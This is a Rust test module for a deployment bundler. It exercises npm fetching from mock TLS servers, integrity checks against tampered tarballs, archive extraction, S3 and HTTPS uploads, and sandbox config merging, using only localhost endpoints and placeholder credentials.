        fs::write(proj.join("dist/assets/app.css"), "body{}").unwrap();

        let args = vec![
            "aether-bundler".to_string(),
            proj.to_string_lossy().to_string(),
            "--name".to_string(),
            "my-site".to_string(),
            "--id".to_string(),
            "site-static-1".to_string(),
            "--instances-path".to_string(),
            instances_root.to_string_lossy().to_string(),
        ];
        let mut tmp_clean = None;
        run_bundler_with_options(&args, &mut tmp_clean, &BundlerRuntimeOptions::default())
            .expect("pure static bundle should succeed without podman/docker");

        assert!(
            !proj.join("Dockerfile").exists(),
            "pure static bundle must not generate a Dockerfile"
        );
        let inst_dir = instances_root.join("site-static-1");
        let link = inst_dir.join("static");
        let target = fs::read_link(&link).unwrap();
        let target_str = target.to_string_lossy();
        assert!(
            target_str.starts_with("static-releases/2.1.0-"),
            "Expected immutable release symlink, got {:?}",
            target
        );
        assert_eq!(
            fs::read_to_string(link.join("index.html")).unwrap(),
            "<h1>Hello Static</h1>"
        );
        assert_eq!(
            fs::read_to_string(link.join("assets/app.css")).unwrap(),
            "body{}"
        );

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn test_version_from_source_spec_parsing() {
        assert_eq!(
            version_from_source_spec("@scope/pkg@1.2.3").as_deref(),
            Some("1.2.3")
        );
        assert_eq!(
            version_from_source_spec("my-app@v2.0.0").as_deref(),
            Some("2.0.0")
        );
        assert_eq!(version_from_source_spec("my-app@latest"), None);
        assert_eq!(version_from_source_spec("./local"), None);
    }

    #[test]
    fn test_resolve_dockerfile_prefers_aether_docker() {
        let dir =
            std::env::temp_dir().join(format!("aether-docker-resolve-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("Dockerfile"), "FROM node:alpine\n").unwrap();
        fs::write(dir.join("aether.docker"), "FROM python:3.12-slim\n").unwrap();

        let resolved = resolve_dockerfile_path(&dir);
        assert_eq!(
            resolved.file_name().and_then(|n| n.to_str()),
            Some("aether.docker")
        );

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_resolve_dockerfile_falls_back_to_dockerfile() {
        let dir =
            std::env::temp_dir().join(format!("aether-docker-fallback-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();

        let resolved = resolve_dockerfile_path(&dir);
        assert_eq!(
            resolved.file_name().and_then(|n| n.to_str()),
            Some("Dockerfile")
        );

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_e2e_pure_rust_bundler_npm_zip_tgz_s3_https_and_sftp_retirement_with_empty_path() {
        if std::env::var_os("AETHER_EMPTY_PATH_CHILD").is_none() {
            let exe = std::env::current_exe().unwrap();
            let output = std::process::Command::new(exe)
                .env("PATH", "")
                .env("AETHER_EMPTY_PATH_CHILD", "1")
                .arg("--exact")
                .arg(
                    "tests::test_e2e_pure_rust_bundler_npm_zip_tgz_s3_https_and_sftp_retirement_with_empty_path",
                )
                .arg("--nocapture")
                .output()
                .unwrap();
            let stdout = String::from_utf8_lossy(&output.stdout);
            let stderr = String::from_utf8_lossy(&output.stderr);
            assert!(
                output.status.success(),
                "Empty-PATH child test failed ({}):\n{}\n{}",
                output.status,
                stdout,
                stderr
            );
            assert!(
                stdout.contains("1 passed"),
                "Expected 1 test to run in child:\n{}\n{}",
                stdout,
                stderr
            );
            return;
        }
        assert_eq!(env::var("AETHER_EMPTY_PATH_CHILD").as_deref(), Ok("1"));
        assert!(env::var("PATH").unwrap_or_default().is_empty());

        let kp = P384Keypair::from_secret_bytes(&[0x93u8; 48]).unwrap();
        let (cert_der, _) =
            generate_self_signed_p384_cert("localhost", &["localhost", "127.0.0.1"], &kp);
        let srv_tls = Arc::new(TlsServerConfig::new(vec![cert_der.clone()], kp));

        let mut roots = RootCertStore::new();
        roots.add_der(&cert_der).unwrap();
        let client_tls = TlsClientConfig::with_root_store(roots);

        let test_root =
            std::env::temp_dir().join(format!("aether_bundler_e2e_{}", std::process::id()));
        let _ = fs::remove_dir_all(&test_root);
        let instances_root = test_root.join("instances");
        fs::create_dir_all(&instances_root).unwrap();

        // --- Part 1: Scoped npm @scope/pkg@^1.2.0 -> Cross-origin HTTPS CDN -> S3 HTTPS Upload ---
        let npm_tgz = build_tgz_archive(
            "package",
            &[
                (
                    "package.json",
                    br#"{"name":"@scope/pkg","version":"1.2.5","main":"index.js"}"#,
                    0o644,
                ),
                ("index.js", b"console.log('hello');\n", 0o644),
                ("bin/boot.sh", b"#!/bin/sh\necho boot\n", 0o755),
            ],
        );
        let npm_integrity = format!("sha512-{}", encode_base64(&Sha512::digest(&npm_tgz)));

        let cdn_listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let cdn_port = cdn_listener.local_addr().unwrap().port();
        let cdn_auth_leaked = Arc::new(Mutex::new(false));
        let cdn_auth_clone = Arc::clone(&cdn_auth_leaked);
        let cdn_tls = Arc::clone(&srv_tls);
        let npm_tgz_clone = npm_tgz.clone();

        let cdn_thread = thread::spawn(move || {
            let (tcp, _) = cdn_listener.accept().unwrap();
            let mut tls = TlsStream::accept(tcp, &cdn_tls).unwrap();
            let (_req, hdrs, _) = read_http_request_with_body(&mut tls);
            if hdrs.iter().any(|(k, _)| k == "authorization") {
                *cdn_auth_clone.lock().unwrap() = true;
            }
            let head = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/gzip\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                npm_tgz_clone.len()
            );
            tls.write_all(head.as_bytes()).unwrap();
            tls.write_all(&npm_tgz_clone).unwrap();
            tls.flush().unwrap();
        });

        let reg_listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let reg_port = reg_listener.local_addr().unwrap().port();
        let reg_tls = Arc::clone(&srv_tls);
        let packument_str =
            webergency_stack_core::codec::json::to_string(&webergency_stack_core::json!({
                "name": "@scope/pkg",
                "dist-tags": { "latest": "1.2.5" },
                "versions": {
                    "1.1.0": {
                        "version": "1.1.0",
                        "dist": {
                            "tarball": format!("https://localhost:{}/tgz/pkg-1.1.0.tgz", reg_port),
                            "integrity": npm_integrity
                        }
                    },
                    "1.2.5": {
                        "version": "1.2.5",
                        "dist": {
                            "tarball": format!("https://localhost:{}/tgz/pkg-1.2.5.tgz", reg_port),
                            "integrity": npm_integrity
                        }
                    },
                    "2.0.0": {
                        "version": "2.0.0",
                        "dist": {
                            "tarball": format!("https://localhost:{}/tgz/pkg-2.0.0.tgz", reg_port),
                            "integrity": npm_integrity
                        }
                    }
                }
            }));

        let reg_thread = thread::spawn(move || {
            for _ in 0..2 {
                let (tcp, _) = reg_listener.accept().unwrap();
                let mut tls = TlsStream::accept(tcp, &reg_tls).unwrap();
                let (req_line, hdrs, _) = read_http_request_with_body(&mut tls);
                assert_eq!(
                    hdrs.iter()
                        .find(|(k, _)| k == "authorization")
                        .map(|(_, v)| v.as_str()),
                    Some("Bearer npm-secret-tok")
                );
                if req_line.contains("/@scope%2Fpkg ") {
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        packument_str.len(),
                        packument_str
                    );
                    tls.write_all(resp.as_bytes()).unwrap();
                } else {
                    let loc = format!("https://127.0.0.1:{}/cdn/pkg-1.2.5.tgz", cdn_port);
                    let resp = format!(
                        "HTTP/1.1 302 Found\r\nLocation: {}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                        loc
                    );
                    tls.write_all(resp.as_bytes()).unwrap();
                }
                tls.flush().unwrap();
            }
        });

        let s3_listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let s3_port = s3_listener.local_addr().unwrap().port();
        let s3_tls = Arc::clone(&srv_tls);
        let s3_uploaded_req = Arc::new(Mutex::new((String::new(), Vec::<u8>::new())));
        let s3_uploaded_clone = Arc::clone(&s3_uploaded_req);

        let s3_thread = thread::spawn(move || {
            let (tcp, _) = s3_listener.accept().unwrap();
            let mut tls = TlsStream::accept(tcp, &s3_tls).unwrap();
            let (req_line, _hdrs, body) = read_http_request_with_body(&mut tls);
            *s3_uploaded_clone.lock().unwrap() = (req_line, body);
            tls.write_all(
                b"HTTP/1.1 200 OK\r\nETag: \"mock-etag\"\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
            )
            .unwrap();
            tls.flush().unwrap();
        });

        let mut cfg = AetherConfig::default();
        cfg.npm.scoped_registries.insert(
            "@scope".to_string(),
            format!("https://localhost:{}", reg_port),
        );
        cfg.npm
            .scoped_tokens
            .insert("@scope".to_string(), "npm-secret-tok".to_string());
        cfg.storage.insert(
            "mock-s3".to_string(),
            StorageTarget::S3(S3StorageConfig {
                endpoint: format!("https://127.0.0.1:{}", s3_port),
                bucket: "pod-bundles".to_string(),
                region: "us-east-1".to_string(),
                access_key_id: "AKIA_TEST".to_string(),
                secret_access_key: "SECRET_TEST".to_string(),
                path_style: true,
            }),
        );
        cfg.storage.insert(
            "retired-sftp".to_string(),
            StorageTarget::Sftp(aether_common::system::SftpStorageConfig {
                host: Some("legacy.example.com".to_string()),
                ..Default::default()
            }),
        );

        let rt_opts = BundlerRuntimeOptions {
            config_override: Some(cfg.clone()),
            tls_config: Some(client_tls.clone()),
            use_env_npm_token: false,
        };

        let mut temp_clean = None;
        let args = vec![
            "aether-bundler".to_string(),
            "@scope/pkg@^1.2.0".to_string(),
            "--name".to_string(),
            "scoped-svc".to_string(),
            "--id".to_string(),
            "inst-npm-1".to_string(),
            "--instances-path".to_string(),
            instances_root.to_str().unwrap().to_string(),
            "--no-build".to_string(),
            "--keep-tmp".to_string(),
            "--upload".to_string(),
            "mock-s3".to_string(),
        ];
        run_bundler_with_options(&args, &mut temp_clean, &rt_opts).unwrap();

        reg_thread.join().unwrap();
        cdn_thread.join().unwrap();
        s3_thread.join().unwrap();

        assert!(
            !*cdn_auth_leaked.lock().unwrap(),
            "Cross-origin CDN must never receive registry Authorization token!"
        );

        // Verify zero .npmrc files exist in temp directory and executable 0o755 was preserved!
        let build_tmp = temp_clean.take().unwrap();
        assert!(!build_tmp.join(".npmrc").exists());
        assert!(!build_tmp.join("package/.npmrc").exists());
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = fs::metadata(build_tmp.join("package/bin/boot.sh"))
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o755);
        }
        let _ = fs::remove_dir_all(&build_tmp);

        // Verify uploaded S3 bundle is a valid gzip-compressed tar archive containing inst-npm-1/package.json
        let (s3_req_line, s3_body) = s3_uploaded_req.lock().unwrap().clone();
        assert!(s3_req_line.starts_with("PUT /pod-bundles/inst-npm-1-pod.tar.gz?"));
        assert!(s3_req_line.contains("X-Amz-Signature="));
        assert_eq!(&s3_body[..2], &[0x1f, 0x8b]);

        let verify_bundle_path = test_root.join("uploaded-s3.tar.gz");
        let verify_extract_dir = test_root.join("verified-s3-extract");
        fs::write(&verify_bundle_path, &s3_body).unwrap();
        safe_extract_tar_gz_file_with_options(
            &verify_bundle_path,
            &verify_extract_dir,
            ArchiveExtractOptions::default(),
        )
        .unwrap();
        assert!(verify_extract_dir.join("inst-npm-1/package.json").exists());
        assert!(!verify_extract_dir.join("inst-npm-1/.npmrc").exists());

        // --- Part 2: 1-byte tampered npm tarball aborts BEFORE extraction ---
        let mut tampered_tgz = npm_tgz.clone();
        let flip_idx = tampered_tgz.len() - 6;
        tampered_tgz[flip_idx] ^= 0xff;

        let tamper_listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let tamper_port = tamper_listener.local_addr().unwrap().port();
        let tamper_tls = Arc::clone(&srv_tls);
        let tamper_packument =
            webergency_stack_core::codec::json::to_string(&webergency_stack_core::json!({
                "name": "tampered-mod",
                "dist-tags": { "latest": "1.0.0" },
                "versions": {
                    "1.0.0": {
                        "version": "1.0.0",
                        "dist": {
                            "tarball": format!("https://127.0.0.1:{}/tampered.tgz", tamper_port),
                            "integrity": npm_integrity
                        }
                    }
                }
            }));
        let tamper_thread = thread::spawn(move || {
            for _ in 0..2 {
                let (tcp, _) = tamper_listener.accept().unwrap();
                let mut tls = TlsStream::accept(tcp, &tamper_tls).unwrap();
                let (req_line, _, _) = read_http_request_with_body(&mut tls);
                if req_line.contains("/tampered-mod ") {
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        tamper_packument.len(),
                        tamper_packument
                    );
                    tls.write_all(resp.as_bytes()).unwrap();
                } else {
                    let head = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/gzip\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        tampered_tgz.len()
                    );
                    tls.write_all(head.as_bytes()).unwrap();
                    tls.write_all(&tampered_tgz).unwrap();
                }
                tls.flush().unwrap();
            }
        });

        let mut tamper_cfg = cfg.clone();
        tamper_cfg.npm.registry = Some(format!("https://127.0.0.1:{}", tamper_port));
        let tamper_rt = BundlerRuntimeOptions {
            config_override: Some(tamper_cfg),
            tls_config: Some(client_tls.clone()),
            use_env_npm_token: false,
        };
        let mut tamper_clean = None;
        let tamper_err = run_bundler_with_options(
            &[
                "aether-bundler".to_string(),
                "tampered-mod@1.0.0".to_string(),
                "--name".to_string(),
                "tamper-svc".to_string(),
                "--id".to_string(),
                "inst-tamper".to_string(),
                "--instances-path".to_string(),
                instances_root.to_str().unwrap().to_string(),
                "--no-build".to_string(),
            ],
            &mut tamper_clean,
            &tamper_rt,
        )
        .unwrap_err();
        tamper_thread.join().unwrap();
        assert!(tamper_err.contains("SHA-512 integrity check failed"));
        assert!(!instances_root.join("inst-tamper").exists());
        if let Some(p) = tamper_clean {
            assert!(!p.join("package").exists());
            let _ = fs::remove_dir_all(p);
        }

        // --- Part 3: Remote HTTPS .zip & .tgz extraction (preserving 0o755) + Streaming HTTPS PUT upload ---
        let zip_bytes = build_zip_archive(
            "repo-main",
            &[
                ("aether.yaml", b"name: zip-app\nruntime: node\n", 0o644),
                ("bin/start.sh", b"#!/bin/sh\necho start\n", 0o755),
            ],
        );

        let zip_srv_listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let zip_srv_port = zip_srv_listener.local_addr().unwrap().port();
        let zip_srv_tls = Arc::clone(&srv_tls);
        let http_upload_captured = Arc::new(Mutex::new((
            Vec::<(String, String)>::new(),
            Vec::<u8>::new(),
        )));
        let http_upload_clone = Arc::clone(&http_upload_captured);

        let zip_and_upload_thread = thread::spawn(move || {
            // 1. Serve .zip download
            {
                let (tcp, _) = zip_srv_listener.accept().unwrap();
                let mut tls = TlsStream::accept(tcp, &zip_srv_tls).unwrap();
                let _ = read_http_request_with_body(&mut tls);
                let head = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/zip\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    zip_bytes.len()
                );
                tls.write_all(head.as_bytes()).unwrap();
                tls.write_all(&zip_bytes).unwrap();
                tls.flush().unwrap();
            }
            // 2. Receive HTTPS PUT bundle upload
            {
                let (tcp, _) = zip_srv_listener.accept().unwrap();
                let mut tls = TlsStream::accept(tcp, &zip_srv_tls).unwrap();
                let (req_line, hdrs, body) = read_http_request_with_body(&mut tls);
                assert!(req_line.starts_with("PUT /upload/bundle "));
                *http_upload_clone.lock().unwrap() = (hdrs, body);
                tls.write_all(
                    b"HTTP/1.1 201 Created\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                )
                .unwrap();
                tls.flush().unwrap();
            }
        });

        let mut http_cfg = cfg.clone();
        let mut custom_hdrs = HashMap::new();
        custom_hdrs.insert("X-Upload-Auth".to_string(), "token-xyz".to_string());
        http_cfg.storage.insert(
            "https-put".to_string(),
            StorageTarget::Http(HttpStorageConfig {
                url: format!("https://127.0.0.1:{}/upload/bundle", zip_srv_port),
                method: Some("PUT".to_string()),
                headers: Some(custom_hdrs),
                token: Some("bearer-upload-secret".to_string()),
            }),
        );
        let zip_rt = BundlerRuntimeOptions {
            config_override: Some(http_cfg),
            tls_config: Some(client_tls.clone()),
            use_env_npm_token: false,
        };

        let mut zip_clean = None;
        run_bundler_with_options(
            &[
                "aether-bundler".to_string(),
                format!("https://127.0.0.1:{}/releases/app.zip", zip_srv_port),
                "--name".to_string(),
                "zip-svc".to_string(),
                "--id".to_string(),
                "inst-zip-1".to_string(),
                "--instances-path".to_string(),
                instances_root.to_str().unwrap().to_string(),
                "--no-build".to_string(),
                "--keep-tmp".to_string(),
                "--upload".to_string(),
                "https-put".to_string(),
            ],
            &mut zip_clean,
            &zip_rt,
        )
        .unwrap();

        zip_and_upload_thread.join().unwrap();

        let zip_tmp = zip_clean.take().unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let script_mode = fs::metadata(zip_tmp.join("extracted/repo-main/bin/start.sh"))
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(script_mode, 0o755);
        }
        let _ = fs::remove_dir_all(&zip_tmp);

        let (up_hdrs, up_body) = http_upload_captured.lock().unwrap().clone();
        assert_eq!(
            up_hdrs
                .iter()
                .find(|(k, _)| k == "authorization")
                .map(|(_, v)| v.as_str()),
            Some("Bearer bearer-upload-secret")
        );
        assert_eq!(
            up_hdrs
                .iter()
                .find(|(k, _)| k == "x-upload-auth")
                .map(|(_, v)| v.as_str()),
            Some("token-xyz")
        );
        assert_eq!(&up_body[..2], &[0x1f, 0x8b]);

        // Also verify remote HTTPS .tgz archive URL extraction preserving 0o755
        let remote_tgz_bytes = build_tgz_archive(
            "release-v1",
            &[
                ("aether.yaml", b"name: tgz-app\nruntime: node\n", 0o644),
                ("bin/entry.sh", b"#!/bin/sh\necho entry\n", 0o755),
            ],
        );
        let tgz_srv_listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let tgz_srv_port = tgz_srv_listener.local_addr().unwrap().port();
        let tgz_srv_tls = Arc::clone(&srv_tls);
        let tgz_thread = thread::spawn(move || {
            let (tcp, _) = tgz_srv_listener.accept().unwrap();
            let mut tls = TlsStream::accept(tcp, &tgz_srv_tls).unwrap();
            let _ = read_http_request_with_body(&mut tls);
            let head = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/gzip\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                remote_tgz_bytes.len()
            );
            tls.write_all(head.as_bytes()).unwrap();
            tls.write_all(&remote_tgz_bytes).unwrap();
            tls.flush().unwrap();
        });
        let mut tgz_clean = None;
        run_bundler_with_options(
            &[
                "aether-bundler".to_string(),
                format!("https://127.0.0.1:{}/releases/app.tgz", tgz_srv_port),
                "--name".to_string(),
                "tgz-svc".to_string(),
                "--id".to_string(),
                "inst-tgz-1".to_string(),
                "--instances-path".to_string(),
                instances_root.to_str().unwrap().to_string(),
                "--no-build".to_string(),
                "--keep-tmp".to_string(),
            ],
            &mut tgz_clean,
            &zip_rt,
        )
        .unwrap();
        tgz_thread.join().unwrap();
        let tgz_tmp = tgz_clean.take().unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let script_mode = fs::metadata(tgz_tmp.join("extracted/release-v1/bin/entry.sh"))
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(script_mode, 0o755);
        }
        let _ = fs::remove_dir_all(&tgz_tmp);

        // --- Part 4: Explicit SFTP retirement errors (both named target and sftp:// URL) ---
        let mut sftp_clean = None;
        let sftp_err1 = run_bundler_with_options(
            &[
                "aether-bundler".to_string(),
                ".".to_string(),
                "--name".to_string(),
                "svc".to_string(),
                "--upload".to_string(),
                "retired-sftp".to_string(),
            ],
            &mut sftp_clean,
            &rt_opts,
        )
        .unwrap_err();
        assert!(sftp_err1.contains("retired"));
        assert!(sftp_err1.contains("\"s3\""));
        assert!(sftp_err1.contains("\"http\""));

        let sftp_err2 = run_bundler_with_options(
            &[
                "aether-bundler".to_string(),
                ".".to_string(),
                "--name".to_string(),
                "svc".to_string(),
                "--upload".to_string(),
                "sftp://files.example.com/uploads".to_string(),
            ],
            &mut sftp_clean,
            &rt_opts,
        )
        .unwrap_err();
        assert!(sftp_err2.contains("retired"));
        assert!(sftp_err2.contains("\"s3\""));
        assert!(sftp_err2.contains("\"http\""));

        let _ = fs::remove_dir_all(&test_root);
    }

    #[test]
    fn test_merge_sandbox_entry_preserves_existing_fields() {
        let mut entry = webergency_stack_core::json!({
            "name": "svc",
            "sandbox": {
                "id": 7,
                "image": "ghcr.io/org/app:1.0",
                "mounts": ["/host:/container:ro"],
                "workdir": "/app",
                "replicaSandboxes": [7, 8],
                "command": ["old-cmd"],
                "ports": {"3000": "old.example.com"}
            }
        });
        let updates = webergency_stack_core::json!({
            "id": 7,
            "command": ["new-cmd"],
            "allowedDomains": ["api.example.com"],
            "allowedIPs": [],
            "ports": {"3000": "new.example.com"},
            "vpn": null,
            "staticConfig": null,
            "isolation": "gvisor"
        });

        merge_sandbox_entry(&mut entry, updates);

        let sb = entry.get("sandbox").unwrap();
        assert_eq!(sb.get("id").and_then(|v| v.as_u64()), Some(7));
        assert_eq!(
            sb.get("image").and_then(|v| v.as_str()),
            Some("ghcr.io/org/app:1.0")
        );
        assert_eq!(
            sb.get("workdir").and_then(|v| v.as_str()),
            Some("/app")
        );
        assert_eq!(
            sb.get("mounts")
                .and_then(|v| v.as_array())
                .map(|a| a.len()),
            Some(1)
        );
        assert_eq!(
            sb.get("replicaSandboxes")
                .and_then(|v| v.as_array())
                .map(|a| a.iter().filter_map(|x| x.as_u64()).collect::<Vec<_>>()),
            Some(vec![7, 8])
        );
        assert_eq!(
            sb.get("command")
                .and_then(|v| v.as_array())
                .and_then(|a| a.first())
                .and_then(|v| v.as_str()),
            Some("new-cmd")
        );
        assert_eq!(
            sb.get("ports")
                .and_then(|v| v.get("3000"))
                .and_then(|v| v.as_str()),
            Some("new.example.com")
        );
        assert_eq!(
            sb.get("isolation").and_then(|v| v.as_str()),
            Some("gvisor")
        );
    }

    #[test]
    fn test_write_file_atomic_and_static_builder_hardening() {
        let dir = std::env::temp_dir().join(format!(
            "aether_bundler_atomic_test_{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();

        let reg_path = dir.join("instances.json");
        write_file_atomic(&reg_path, br#"{"ok":true}"#).unwrap();
        assert_eq!(fs::read_to_string(&reg_path).unwrap(), r#"{"ok":true}"#);
        let leftovers: Vec<_> = fs::read_dir(&dir)
            .unwrap()
            .flatten()
            .filter(|e| e.file_name().to_string_lossy().contains(".tmp."))
            .collect();
        assert!(leftovers.is_empty());

        // Passing a directory as target must return Err (no silent discard)
        let dir_target = dir.join("is_a_dir");
        fs::create_dir_all(&dir_target).unwrap();
        assert!(write_file_atomic(&dir_target, b"x").is_err());

        // npmrc generation includes scoped registry & auth token
        let mut npm_cfg = aether_common::system::NpmConfig::default();
        npm_cfg.registry = Some("https://registry.npmjs.org/".to_string());
        npm_cfg.token = Some("default-tok".to_string());
        npm_cfg
            .scoped_registries
            .insert("@corp".to_string(), "https://npm.corp.internal/".to_string());
        npm_cfg
            .scoped_tokens
            .insert("@corp".to_string(), "corp-tok".to_string());
        let npmrc = build_npmrc_content(&npm_cfg, None).unwrap();
        assert!(npmrc.contains("registry=https://registry.npmjs.org/"));
        assert!(npmrc.contains("//registry.npmjs.org/:_authToken=default-tok"));
        assert!(npmrc.contains("@corp:registry=https://npm.corp.internal/"));
        assert!(npmrc.contains("//npm.corp.internal/:_authToken=corp-tok"));

        // Static builder args include CPU, memory, PID caps, container name, and read-only npmrc mount
        let npmrc_path = dir.join(".npmrc");
        let args = build_static_builder_args(
            "aether-static-builder-1-0",
            &dir,
            "node:alpine",
            "npm install && npm run build",
            Some(&npmrc_path),
        );
        for required in [
            "--name",
            "aether-static-builder-1-0",
            "--cpus=2",
            "-m",
            "2g",
            "--pids-limit=512",
            "NPM_CONFIG_USERCONFIG=/tmp/.aether-npmrc",
        ] {
            assert!(args.iter().any(|a| a == required), "Missing arg: {}", required);
        }
        assert!(
            args.iter()
                .any(|a| a == &format!("{}:/tmp/.aether-npmrc:ro", npmrc_path.display()))
        );

        let _ = fs::remove_dir_all(&dir);
    }
}
